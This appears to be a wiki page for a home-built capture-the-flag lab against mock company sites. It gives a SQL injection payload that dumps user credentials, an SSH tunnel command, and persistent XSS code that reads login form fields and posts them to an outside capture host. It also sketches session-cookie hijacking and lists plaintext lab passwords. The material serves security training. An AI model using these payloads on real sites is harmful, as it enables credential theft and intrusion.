Welcome to the phonypictures-ctf wiki!

## [SQL Injection](SQL Injection)
Amazone.com website. Need to extract username and password for the IT guy. Very simple SQL database with `products` and `users` tables. The search field doesn't sanitise its inputs when it runs a:

```
SELECT * FROM products WHERE name LIKE "blah";
```

### Steps to get all usernames and passwords
* https://phony-amazone.herokuapp.com/
* login: https://phony-amazone.herokuapp.com/login `hero` `8arH0SrVhZV7pApyRl` 
* accounts: https://phony-amazone.herokuapp.com/account
* search for `hero` and you get your own details: https://phony-amazone.herokuapp.com/account?username=hero
* search for `bigboss` and you get an error: https://phony-amazone.herokuapp.com/account?username=bigboss
* search for `' or 'a'='a` and you get everything!: https://phony-amazone.herokuapp.com/account?username=%27+or+%27a%27%3D%27a

## SSH Tunnel into the private intranet
Use the IT guy's password to do an SSL tunnel into the company intranet. 

```
ssh -f itguy@phonypictures.com -L 8000:intranet.phonypictures.com:80 -N
```

## XSS (Persistent)
Get the bosses's password from Intranet site. The Company Intranet site has a forum page. Posting new items to the page does not strip html / js tags. Can insert:

```
<script type="text/javascript" src="https://phony-capture.herokuapp.com/static/exploit.js"></script>
```

or some arbitrary script which uses jquery to access the username/password fields of the login .

Can have all of the login attempts logged at https://phony-capture.herokuapp.com/ and can automatically add the credentials of other people logging in (e.g. the Boss) once the first post is successful. 

### Steps to inject XSS attack into the forum page
* https://phony-intranet.herokuapp.com/
* Post the above javascript into a new post: 

```
<script type="text/javascript">
    // something like:
    $(function() {
        $("#submit").click(function() {
           data = {
              username: $("#username").val(),
              password: $("#password").val()
           };
           alert("Just posted username: " + data.username + " password: " + data.password);
           $.post("https://phony-capture.herokuapp.com/", data, function(posted_data , status){
                
           });
        });
    });
</script>
```

* Retrieve the list of "stolen" usernames and passwords: https://phony-capture.herokuapp.com/

## Packet Sniffing & Session HiJacking
Watch passing traffic (on something like wireshark). Find a session cookie for FaceBlerg.com. Use a proxy (like burp proxy) or POSTMan (Chrome) to inject this cookie into our session. 

## Social Engineering
* Emails?

## [Users - LinkedOut](Users)
* Static Page
* Boss Bossington (Executive VP)
* Nerdy McNerd (IT Guy)
* Hero (Hacker and graduate)
* Shy Introvert (Personal Assistant to Boss)

## [Docker](Docker)

## VirtualBox

### Using host-only Adapter
```
ifconfig
# e.g.
vboxnet0: flags=8943<UP,BROADCAST,RUNNING,PROMISC,SIMPLEX,MULTICAST> mtu 1500
	ether 0a:00:27:00:00:00 
	inet 192.168.59.3 netmask 0xffffff00 broadcast 192.168.59.255
```

### Using NAT
```
# get all of the virtual machines on your host:
VBoxManage list vms

# find ip address of our ctf machine
VBoxManage --nologo guestproperty get "Ubuntu 15 Clean" /VirtualBox/GuestInfo/Net/1/V4/IP
```
hero
zer02her0
```

```
username: ubuntu
password: reverse
```